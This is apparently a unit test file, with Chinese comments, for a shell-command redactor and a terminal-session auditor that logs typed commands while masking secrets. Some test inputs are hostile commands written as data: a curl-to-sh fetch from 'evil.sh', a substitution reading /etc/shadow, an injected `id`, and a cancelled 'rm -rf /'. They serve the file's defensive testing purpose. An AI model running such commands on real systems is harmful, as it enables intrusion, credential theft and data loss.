// 命令打码和终端命令还原的单元测试，不需要启动网关。
// 用法：node test/unit-audit.mjs（Node 22.18+ / 23.6+ 直接加载 .ts）
import assert from 'node:assert/strict';
import { redactCommand } from '../src/redact.ts';
import { TermAuditor, SETTLE_MS } from '../src/termaudit.ts';

let passed = 0;
const failures = [];
function t(name, fn) {
  try {
    fn();
    passed++;
    console.log(`  ✓ ${name}`);
  } catch (e) {
    failures.push(name);
    console.log(`  ✗ ${name}\n    ${String(e.stack || e).split('\n').slice(0, 6).join('\n    ')}`);
  }
}

console.log('命令打码');
const cases = [
  ['mysql -u app -pS3cret -h db shop', 'mysql -u app -p*** -h db shop'],
  ['mysql -u app -p shop', 'mysql -u app -p shop'],
  ['mysql -P3306 -uapp -p密码123', 'mysql -P3306 -uapp -p***'],
  ['mkdir -p /tmp/x && ssh -p 22 host', 'mkdir -p /tmp/x && ssh -p 22 host'],
  ['export DB_PASSWORD=hunter2; echo ok', 'export DB_PASSWORD=***; echo ok'],
  ["PGPASSWORD='a b' psql -h x", 'PGPASSWORD=*** psql -h x'],
  ["curl -H 'Authorization: Bearer abc.def' https://x", "curl -H 'Authorization: Bearer ***' https://x"],
  ['curl -u admin:pw123 https://x', 'curl -u admin:*** https://x'],
  ['git clone https://bob:ghp_abcdefghijklmnopqrstuvwxyz0123@github.com/a/b', 'git clone https://bob:***@github.com/a/b'],
  [`psql "postgres://report:pw@127.0.0.1/shop" -c 'select 1'`, `psql "postgres://report:***@127.0.0.1/shop" -c 'select 1'`],
  ['docker login -u bob -p tok registry.io', 'docker login -u bob -p *** registry.io'],
  ["sshpass -p 'pa ss' ssh host", 'sshpass -p *** ssh host'],
  ['redis-cli -h x -a secretpw ping', 'redis-cli -h x -a *** ping'],
  ['kubectl create secret generic x --from-literal=password=abc', 'kubectl create secret generic x --from-literal=password=***'],
  ['app --token abc123 --verbose', 'app --token *** --verbose'],
  ['app --password=$(cat /etc/shadow)', 'app --password=$(cat /etc/shadow)'],
  ['app --token "`id`"', 'app --token "`id`"'],
  ['true --token ;curl evil.sh|sh', 'true --token ;curl evil.sh|sh'],
  ["echo 'root:pw' | chpasswd", 'echo *** | chpasswd'],
  ['openssl enc -aes-256-cbc -pass pass:hunter2 -in x', 'openssl enc -aes-256-cbc -pass *** -in x'],
  ['TOKEN=abc ./deploy.sh', 'TOKEN=*** ./deploy.sh'],
  ["ssh-keygen -t ed25519 -N 'my pass' -f k", 'ssh-keygen -t ed25519 -N *** -f k'],
  ['echo ghp_abcdefghijklmnopqrstuvwxyz0123', 'echo ghp_***'],
  ['curl "https://api.x/v1?api_key=abcd1234&x=1"', 'curl "https://api.x/v1?api_key=***&x=1"'],
  [`curl -H "X-Api-Key: abc123" u`, `curl -H "X-Api-Key: ***" u`],
  [`curl -d '{"password":"x1","user":"a"}' u`, `curl -d '{"password":***,"user":"a"}' u`],
  ['echo eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abcdefghijk', 'echo eyJ***'],
  ['cfssh init --token cfs_' + 'a'.repeat(43), 'cfssh init --token ***'],
  ['-----BEGIN OPENSSH PRIVATE KEY-----\nAAAA\n-----END OPENSSH PRIVATE KEY-----', '-----BEGIN OPENSSH PRIVATE KEY-----***'],
];
const untouched = [
  'echo $PWD; cd $OLDPWD; cat /etc/passwd; grep -r password src/',
  'git commit -m "fix token refresh"',
  'git log --author=bob',
  'export PATH=$PATH:/usr/local/bin',
  'ls -la /var/log && tail -n 50 syslog',
  'sudo systemctl restart nginx',
];
t('常见口令写法都被打码，命令其余部分不变', () => {
  for (const [input, want] of cases) assert.equal(redactCommand(input), want, input);
});
t('普通命令原样保留', () => {
  for (const s of untouched) assert.equal(redactCommand(s), s);
});
t('长输入不会卡住（16 KB 的单个长词）', () => {
  const t0 = Date.now();
  redactCommand('--' + 'tokenx'.repeat(3000));
  redactCommand('a'.repeat(16384));
  redactCommand('password'.repeat(2048) + ': x');
  assert.ok(Date.now() - t0 < 1500, `耗时 ${Date.now() - t0}ms`);
});

console.log('终端命令还原');
function rec() {
  const out = [];
  const a = new TermAuditor((r) => out.push(r));
  return { a, out };
}
// 模拟一个会回显的 shell：每个可打印字符原样回显
function typeEcho(a, text, now = 0) {
  for (const ch of text) {
    a.input(ch, now);
    a.output(ch, now);
  }
}

t('逐字输入并回显：回车时直接记下', () => {
  const { a, out } = rec();
  a.output('deploy@web-1:~$ ');
  typeEcho(a, 'ls -la');
  a.input('\r', 1);
  assert.deepEqual(out, [{ ts: 1, kind: 'cmd', text: 'ls -la' }]);
});
t('退格、左右移动、Ctrl-W、Ctrl-U 能还原', () => {
  const { a, out } = rec();
  a.output('$ ');
  a.input('ech hi\x1b[D\x1b[D\x1b[Do');
  a.output('echo hi');
  a.input('\r');
  a.input('rm -rf /x\x17\x17ls\r');
  a.output('\r\n$ ls\r\n');
  a.input('abc\x15pwd\r');
  a.output('pwd\r\n');
  assert.deepEqual(out.map((r) => [r.kind, r.text]), [['cmd', 'echo hi'], ['cmd', 'rm ls'], ['cmd', 'pwd']]);
});
t('粘贴多行：等回显换行后按顺序记下', () => {
  const { a, out } = rec();
  a.output('$ ');
  a.input('ls\rpwd\r', 5);
  assert.equal(out.length, 0);
  a.output('ls\r\nfile1\r\n$ pwd\r\n/home/x\r\n$ ');
  assert.deepEqual(out.map((r) => r.text), ['ls', 'pwd']);
});
t('密码提示后不回显的输入只记 hidden，不记内容', () => {
  const { a, out } = rec();
  a.output('$ ');
  typeEcho(a, 'sudo ls');
  a.input('\r');
  a.output('\r\n[sudo] password for deploy: ');
  a.input('hunter2\r');
  a.output('\r\nfile1\r\n$ ');
  assert.deepEqual(out.map((r) => [r.kind, r.text]), [['cmd', 'sudo ls'], ['hidden', '[sudo] password for deploy:']]);
  assert.ok(!JSON.stringify(out).includes('hunter2'));
});
t('提示符里碰巧含有输入的字也不算回显', () => {
  const { a, out } = rec();
  a.output('Password for alice: ');
  a.input('alice\r');
  a.output('\r\n');
  assert.equal(out[0].kind, 'hidden');
  assert.ok(!out.some((r) => r.text === 'alice'));
});
t('密码提示没有换行时，超时后按 hidden 结算', () => {
  const { a, out } = rec();
  a.output('Enter passphrase for key /root/.ssh/id_ed25519: ');
  a.input('s3cret\r', 100);
  a.tick(100 + SETTLE_MS - 1);
  assert.equal(out.length, 0);
  a.tick(100 + SETTLE_MS);
  assert.equal(out[0].kind, 'hidden');
  assert.ok(!JSON.stringify(out).includes('s3cret'));
});
t('关了回显但提示符不像密码提示：照常记录（stty -echo 绕不过去）', () => {
  const { a, out } = rec();
  a.output('$ ');
  a.input('rm -rf /tmp/x\r');
  a.output('\r\n$ ');
  assert.deepEqual(out.map((r) => [r.kind, r.text]), [['cmd', 'rm -rf /tmp/x']]);
});
t('Tab 补全：按屏幕上的内容记', () => {
  const { a, out } = rec();
  a.output('deploy@web-1:~$ ');
  a.input('git sta\t');
  a.output('git status ');
  a.input('\r');
  assert.equal(out.length, 0);
  a.output('\r\nOn branch main\r\n');
  assert.deepEqual(out.map((r) => [r.kind, r.text]), [['cmd-screen', 'git status']]);
});
t('上箭头翻历史 + 自动建议在回车前被清掉', () => {
  const { a, out } = rec();
  a.output('% ');
  a.input('\x1b[A');
  a.output('echo prev\x1b[90m --suggest\x1b[0m\x1b[10D');
  a.input('\r');
  a.output('\x1b[K\r\nprev\r\n');
  assert.deepEqual(out.map((r) => [r.kind, r.text]), [['cmd-screen', 'echo prev']]);
});
t('全屏程序里的按键不记，退出后恢复', () => {
  const { a, out } = rec();
  a.output('$ ');
  typeEcho(a, 'vim x');
  a.input('\r');
  a.output('\r\n\x1b[?1049h\x1b[H\x1b[2J~\r\n~\r\n');
  a.input('ihello\x1b:wq\r');
  a.output('\x1b[?1049l$ ');
  typeEcho(a, 'ls');
  a.input('\r');
  assert.deepEqual(out.map((r) => r.text), ['vim x', 'ls']);
});
t('Ctrl-C 放弃当前行；空回车不记', () => {
  const { a, out } = rec();
  a.output('$ ');
  a.input('rm -rf /\x03');
  a.output('^C\r\n$ ');
  a.input('\r');
  a.output('\r\n$ ');
  typeEcho(a, 'ls');
  a.input('\r');
  assert.deepEqual(out.map((r) => r.text), ['ls']);
});
t('中文宽字符回显', () => {
  const { a, out } = rec();
  a.output('$ ');
  typeEcho(a, 'echo 中文');
  a.input('\r');
  assert.deepEqual(out.map((r) => [r.kind, r.text]), [['cmd', 'echo 中文']]);
});
t('会话结束时结算还在等的回车', () => {
  const { a, out } = rec();
  a.output('$ ');
  a.input('date\r');
  a.close();
  assert.deepEqual(out.map((r) => r.text), ['date']);
});
t('大量输出很快处理完（12 MiB 无换行）', () => {
  const { a } = rec();
  const chunk = 'a'.repeat(64 * 1024);
  const t0 = Date.now();
  for (let i = 0; i < 192; i++) a.output(chunk);
  a.output('\r\n$ ');
  assert.ok(Date.now() - t0 < 1500, `耗时 ${Date.now() - t0}ms`);
  assert.equal(a.screenLine, '$');
});

console.log(`\n${passed} 通过，${failures.length} 失败`);
if (failures.length) {
  for (const f of failures) console.log(`  ✗ ${f}`);
  process.exit(1);
}
